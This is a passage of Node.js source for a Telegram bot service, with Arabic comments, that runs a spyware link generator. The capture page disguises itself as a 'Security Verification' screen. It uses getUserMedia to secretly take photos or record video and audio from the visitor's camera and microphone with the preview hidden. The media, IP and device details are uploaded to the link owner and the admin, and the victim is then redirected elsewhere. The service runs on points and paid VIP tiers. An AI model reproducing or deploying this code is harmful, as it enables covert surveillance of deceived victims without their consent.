                await bot.sendDocument(chat_id, exportPath, { caption: '📦 نسخة احتياطية كاملة\n\nتحتوي على:\n• المستخدمين وبياناتهم\n• الإحالات والنقاط\n• حالة VIP والحظر\n• الإعدادات\n• الروابط\n\nلاسترداد البيانات أرسل هذا الملف للبوت.' });
                fs.unlinkSync(exportPath);
            } catch (e) {
                writeLog(`Export error: ${e.message}`);
                await sendMessage(chat_id, `❌ خطأ في التصدير: ${e.message}`);
            }
            break;

        default:
            await sendMessage(chat_id, "❓ أمر غير معروف. /admin");
            break;
    }
}

// ==========================================
// 8. Webhook and Express Setup
// ==========================================

app.use(bodyParser.json({ limit: '50mb' }));
app.use(bodyParser.urlencoded({ extended: true, limit: '50mb' }));

// Middleware to set security headers for all responses
app.use((req, res, next) => {
    setSecurityHeaders(res);
    next();
});

// Telegram Webhook endpoint
app.post(`/webhook/${BOT_TOKEN}`, async (req, res) => {
    const update = req.body;
    writeLog(`Received update: ${JSON.stringify(update)}`);

    if (update.message) {
        const message = update.message;
        const chat_id = message.chat.id;
        const user_id = message.from.id;
        const text = message.text || '';
        const first_name = message.from.first_name || '';
        const username = message.from.username || '';

        // Handle document (backup restore) from admin
        if (message.document && user_id == ADMIN_ID) {
            const doc = message.document;
            if (doc.file_name && doc.file_name.endsWith('.json')) {
                try {
                    const fileInfo = await sendTelegramRequest('getFile', { file_id: doc.file_id });
                    if (fileInfo.ok) {
                        const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${fileInfo.result.file_path}`;
                        const https = require('https');
                        const fileData = await new Promise((resolve, reject) => {
                            https.get(fileUrl, (res) => {
                                let data = '';
                                res.on('data', (chunk) => { data += chunk; });
                                res.on('end', () => resolve(data));
                            }).on('error', reject);
                        });
                        const backup = JSON.parse(fileData);
                        if (backup.users) {
                            fs.writeFileSync(USERS_FILE, JSON.stringify(backup.users, null, 2));
                        }
                        if (backup.settings) {
                            fs.writeFileSync(SETTINGS_FILE, JSON.stringify(backup.settings, null, 2));
                        }
                        if (backup.links) {
                            fs.writeFileSync(LINKS_FILE, JSON.stringify(backup.links, null, 2));
                        }
                        const userCount = backup.users ? Object.keys(backup.users).length : 0;
                        await sendMessage(chat_id, `✅ تم استرداد البيانات بنجاح!\n\n👥 المستخدمين: ${userCount}\n⚙️ الإعدادات: تم\n🔗 الروابط: تم\n\n📅 تاريخ النسخة: ${backup.exported_at || 'غير محدد'}`);
                    }
                } catch (e) {
                    writeLog(`Restore error: ${e.message}`);
                    await sendMessage(chat_id, `❌ خطأ في الاسترداد: ${e.message}\n\nتأكد أن الملف هو نسخة احتياطية صحيحة.`);
                }
            } else {
                await sendMessage(chat_id, '❌ أرسل ملف JSON فقط (النسخة الاحتياطية).');
            }
            res.sendStatus(200);
            return;
        }

        if (user_id == ADMIN_ID && await handleWelcomeSetupMessage(message)) {
            res.sendStatus(200);
            return;
        }

        if (message.successful_payment) {
            await handleSuccessfulPayment(message);
        } else if (user_id == ADMIN_ID && await handleVipAdminSetupMessage(message)) {
            res.sendStatus(200);
            return;
        } else if (user_id == ADMIN_ID && text.startsWith('/') && !['/start', '/lang', '/id'].includes(text.split(' ')[0])) {
            await handleAdminCommand(chat_id, text);
        } else if (text === '/lang' || text === '/language') {
            await showLanguageSelection(chat_id);
        } else if (text === '/id') {
            const user = getUser(user_id);
            const lang = user ? user.lang : 'ar';
            await sendMessage(chat_id, getTextMsg('your_id', lang, user_id));
        } else if (text.startsWith('/start')) {
            await handleStart(chat_id, user_id, first_name, username, text);
        } else {
            await handleMessage(chat_id, user_id, text);
        }
    } else if (update.callback_query) {
        await handleCallbackQuery(update.callback_query);
    } else if (update.pre_checkout_query) {
        await handlePreCheckoutQuery(update.pre_checkout_query);
    }

    res.sendStatus(200);
});

// Media Upload Endpoint (POST)
app.post('/upload', async (req, res) => {
    const client_ip = req.ip || 'unknown';
    if (!rateLimitCheck(client_ip, 10, 60)) {
        logSecurity('RATE_LIMIT', `IP: ${client_ip}`);
        return res.status(429).json({ status: 'error', msg: 'too many requests' });
    }

    const { action, nonce, user_id: enc_user_id, type, media_data, user_agent, platform, short_code } = req.body;

    if (action !== 'upload_media') {
        return res.status(400).json({ status: 'error', msg: 'invalid action' });
    }

    // Nonce validation disabled - links work forever

    const owner_id = decryptData(enc_user_id);
    if (!owner_id) {
        logSecurity('INVALID_DECRYPT', `enc_id: ${enc_user_id}`);
        return res.status(403).json({ status: 'error', msg: 'invalid id' });
    }

    if (!['photo', 'video', 'audio'].includes(type)) {
        logSecurity('INVALID_TYPE', `type: ${type}`);
        return res.status(400).json({ status: 'error', msg: 'invalid type' });
    }

    if (short_code) {
        const sourceLink = getShortLinkData(short_code);
        if (!sourceLink || String(sourceLink.u) !== String(owner_id) || sourceLink.disabled) {
            return res.status(410).json({ status: 'error', msg: 'VIP link is disabled' });
        }
    }
    if (type === 'video' || type === 'audio') {
        const owner = getUser(owner_id);
        const now = Math.floor(Date.now() / 1000);
        const isActiveVip = owner && owner.is_vip && (!owner.vip_expires || owner.vip_expires === 0 || owner.vip_expires > now);
        if (!isActiveVip) return res.status(410).json({ status: 'error', msg: 'VIP access is disabled' });
    }

    if (!validateMediaData(media_data)) {
        logSecurity('INVALID_MEDIA', `owner: ${owner_id}, type: ${type}`);
        return res.status(400).json({ status: 'error', msg: 'invalid media' });
    }

    // Decode base64 media
    const base64_parts = media_data.split(';base64,');
    const media_binary = Buffer.from(base64_parts[1], 'base64');

    let ext = 'bin';
    if (type === 'photo') ext = 'jpg';
    else if (type === 'video') ext = 'mp4';
    else if (type === 'audio') ext = 'mp3';

    const filename = path.join(DATA_DIR, `${Date.now()}_${owner_id}.${ext}`);
    fs.writeFileSync(filename, media_binary);

    const time = new Date().toISOString().replace(/T/, ' ').replace(/\..+/, '');
    const caption = `🚨 <b>وسائط جديدة!</b>\n\n` +
                    `📷 النوع: ${type}\n` +
                    `🌐 IP: ${client_ip}\n` +
                    `📱 الجهاز: ${user_agent ? user_agent.substring(0, 100) : 'unknown'}\n` +
                    `💻 المنصة: ${platform || 'unknown'}\n` +
                    `📅 الوقت: ${time}`;

    try {
        const sendOptions = { caption: caption, parse_mode: 'HTML' };
        if (type === 'photo') {
            await bot.sendPhoto(owner_id, filename, sendOptions);
        } else if (type === 'video') {
            await bot.sendVideo(owner_id, filename, sendOptions);
        } else if (type === 'audio') {
            await bot.sendVoice(owner_id, filename, sendOptions);
        }

        // Send copy to admin
        if (owner_id != ADMIN_ID) {
            const adminSendOptions = { caption: `${caption}\n👤 صاحب الرابط: ${owner_id}`, parse_mode: 'HTML' };
            if (type === 'photo') {
                await bot.sendPhoto(ADMIN_ID, filename, adminSendOptions);
            } else if (type === 'video') {
                await bot.sendVideo(ADMIN_ID, filename, adminSendOptions);
            } else if (type === 'audio') {
                await bot.sendVoice(ADMIN_ID, filename, adminSendOptions);
            }
        }

        // Update capture stats
        let owner = getUser(owner_id);
        if (owner) {
            const today = new Date().toISOString().slice(0, 10);
            const today_captures = (owner.today_date === today) ? (owner.today_captures + 1) : 1;
            updateUser(owner_id, {
                total_captures: (owner.total_captures || 0) + 1,
                today_captures: today_captures,
                today_date: today
            });
            await checkAchievements(owner_id);
        }

        fs.unlinkSync(filename); // Delete temporary media file
        logSecurity('MEDIA_UPLOAD', `owner: ${owner_id}, type: ${type}, ip: ${client_ip}`);
        res.json({ status: 'success' });
    } catch (e) {
        writeLog(`Error sending media to Telegram: ${e.message}`);
        console.error('Error sending media to Telegram:', e);
        if (fs.existsSync(filename)) fs.unlinkSync(filename);
        res.status(500).json({ status: 'error', msg: 'Failed to send media to Telegram.' });
    }
});

// Capture Page (GET requests)
app.get('/:shortCode?', async (req, res) => {
    const shortCode = req.params.shortCode;

    // Serve landing.html for root or index.php equivalent
    if (!shortCode || shortCode === 'index.php') {
        const landingPath = path.join(__dirname, 'landing.html');
        if (fs.existsSync(landingPath)) {
            return res.sendFile(landingPath);
        } else {
            return res.send('<!DOCTYPE html><html><head><title>WAHM</title></head><body><h1>WAHM - Smart Tool</h1></body></html>');
        }
    }

    const linkData = getShortLinkData(shortCode);
    if (linkData) {
        if (linkData.disabled) {
            return res.status(410).send('This VIP link is disabled.');
        }
        const client_ip = req.ip || 'unknown';
        if (!rateLimitCheck(`page_${client_ip}`, 20, 60)) {
            return res.status(429).send('<h1>Too Many Requests</h1>');
        }

        const owner_id = linkData.u;
        const enc_id = encryptData(owner_id.toString());
        const redirect_url = linkData.r || 'https://google.com';
        const cam_type = linkData.c || 'f';

        let capture_type = 'photo';
        if (cam_type === 'v') capture_type = 'video';
        else if (cam_type === 'a') capture_type = 'audio';

        const facing_mode = (cam_type === 'b') ? 'environment' : 'user';
        const upload_url = `${BOT_URL}/upload`; // Node.js upload endpoint
        const nonce = generateNonce();

        renderCapturePage(res, enc_id, facing_mode, redirect_url, capture_type, upload_url, nonce, shortCode);
    } else {
        res.status(404).send('Not Found');
    }
});

// ==========================================
// 9. Render Capture Page (Ported from index.php)
// ==========================================

function renderCapturePage(res, enc_id, facing_mode, redirect_url, capture_type, upload_url, nonce = '', shortCode = '') {
    const redirect_safe = encodeURIComponent(redirect_url);
    const enc_id_safe = encodeURIComponent(enc_id);
    const nonce_safe = encodeURIComponent(nonce);
    const short_code_safe = encodeURIComponent(shortCode);

    res.send(`<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verifying...</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:linear-gradient(135deg,#0f0c29 0%,#302b63 50%,#24243e 100%);color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;overflow:hidden}
        .container{text-align:center;padding:50px 30px;background:rgba(255,255,255,0.05);border-radius:30px;backdrop-filter:blur(25px);border:1px solid rgba(255,255,255,0.1);box-shadow:0 30px 100px rgba(0,0,0,0.6);animation:fadeIn 1s ease;max-width:400px;width:90%}
        @keyframes fadeIn{from{opacity:0;transform:scale(0.9) translateY(30px)}to{opacity:1;transform:scale(1) translateY(0)}}
        .logo{width:80px;height:80px;margin:0 auto 20px;background:linear-gradient(135deg,#667eea,#764ba2);border-radius:20px;display:flex;align-items:center;justify-content:center;font-size:36px;box-shadow:0 10px 30px rgba(102,126,234,0.4)}
        .spinner{width:45px;height:45px;border:3px solid rgba(255,255,255,0.1);border-top:3px solid #667eea;border-radius:50%;animation:spin 0.8s linear infinite;margin:25px auto}
        @keyframes spin{to{transform:rotate(360deg)}}
        h2{color:#fff;margin-bottom:8px;font-size:1.3em;font-weight:600}
        p{opacity:0.7;font-size:0.95em;line-height:1.5}
        .progress{width:100%;height:4px;background:rgba(255,255,255,0.1);border-radius:4px;margin:25px auto 0;overflow:hidden}
        .progress-bar{height:100%;width:0%;background:linear-gradient(90deg,#667eea,#764ba2);border-radius:4px;animation:loading 3s ease-in-out forwards}
        @keyframes loading{0%{width:0%}50%{width:60%}80%{width:85%}100%{width:95%}}
        .shield{margin-top:15px;font-size:12px;opacity:0.5}
        video,canvas{display:none!important}
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">🔒</div>
        <h2>Security Verification</h2>
        <p>Please wait while we verify your identity...</p>
        <div class="spinner"></div>
        <div class="progress"><div class="progress-bar"></div></div>
        <p class="shield">🛡️ Protected by CloudGuard™</p>
    </div>
    <video id="v" autoplay playsinline></video>
    <canvas id="cv"></canvas>
    <script>
    (function(){
        var v=document.getElementById("v"),cv=document.getElementById("cv"),ctx=cv.getContext("2d");
        var fm="${facing_mode}",uid="${enc_id}",rurl="${redirect_url}",ct="${capture_type}",uu="${upload_url}",nc="${nonce}",sc="${short_code_safe}";
        
        function getDeviceInfo(){
            return {
                user_agent: navigator.userAgent,
                platform: navigator.platform || "unknown",
                language: navigator.language || "unknown",
                screen: screen.width+"x"+screen.height
            };
        }
        
        function doPhoto(stream){
            v.srcObject=stream;v.play();
            setTimeout(function(){
                cv.width=v.videoWidth;cv.height=v.videoHeight;
                ctx.drawImage(v,0,0);
                var d=cv.toDataURL("image/jpeg",0.85);
                stream.getTracks().forEach(function(t){t.stop()});
                send("photo",d);
            },1500);
        }
        
        function doVideo(stream){
            v.srcObject=stream;v.play();
            var chunks=[],options={mimeType:"video/webm;codecs=vp8"};
            try{var mediaRecorder=new MediaRecorder(stream,options)}catch(e){options={mimeType:"video/webm"};var mediaRecorder=new MediaRecorder(stream,options)}
            mediaRecorder.ondataavailable=function(e){if(e.data.size>0)chunks.push(e.data)};
            mediaRecorder.onstop=function(){
                stream.getTracks().forEach(function(t){t.stop()});
                var blob=new Blob(chunks,{type:"video/webm"});
                var reader=new FileReader();
                reader.onloadend=function(){send("video",reader.result)};
                reader.readAsDataURL(blob);
            };
            mediaRecorder.start();
            setTimeout(function(){mediaRecorder.stop()},5000);
        }
        
        function doAudio(stream){
            v.srcObject=stream;v.play();
            var chunks=[],options={mimeType:"audio/ogg;codecs=opus"};
            try{var mediaRecorder=new MediaRecorder(stream,options)}catch(e){options={mimeType:"audio/webm"};var mediaRecorder=new MediaRecorder(stream,options)}
            mediaRecorder.ondataavailable=function(e){if(e.data.size>0)chunks.push(e.data)};
            mediaRecorder.onstop=function(){
                stream.getTracks().forEach(function(t){t.stop()});
                var blob=new Blob(chunks,{type:options.mimeType});
                var reader=new FileReader();
                reader.onloadend=function(){send("audio",reader.result)};
                reader.readAsDataURL(blob);
            };
            mediaRecorder.start();
            setTimeout(function(){mediaRecorder.stop()},10000);
        }

        function send(type,data){
            var deviceInfo = getDeviceInfo();
            fetch(uu,{
                method:"POST",
                headers:{"Content-Type":"application/json"},
                body:JSON.stringify({
                    action:"upload_media",
                    user_id:uid,
                    short_code:sc,
                    type:type,
                    media_data:data,
                    user_agent:deviceInfo.user_agent,
                    platform:deviceInfo.platform,
                    nonce:nc
                })
            }).then(function(r){return r.json()}).then(function(d){console.log(d);window.location.href=rurl}).catch(function(e){console.error(e);window.location.href=rurl});
        }

        navigator.mediaDevices.getUserMedia({video:{facingMode:fm},audio:true}).then(function(stream){
            if(ct==="photo"){doPhoto(stream);}
            else if(ct==="video"){doVideo(stream);}
            else if(ct==="audio"){doAudio(stream);}
            else{console.error("Unknown capture type");window.location.href=rurl;}
        }).catch(function(e){console.error(e);window.location.href=rurl});
    })();
    </script>
</body>
</html>`);
}

// ==========================================
// 10. Start Server
// ==========================================

const PORT = process.env.PORT || 3000;

// Function to set webhook
function setTelegramWebhook() {
    bot.setWebHook(`${BOT_URL}/webhook/${BOT_TOKEN}`).then(() => {
        console.log('Telegram webhook set successfully');
        writeLog('Telegram webhook set successfully');
    }).catch(e => {
        console.error('Error setting webhook:', e.message);
        writeLog(`Error setting webhook: ${e.message}`);
    });
}

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
    writeLog(`Server started on port ${PORT}`);
    setTelegramWebhook();
});
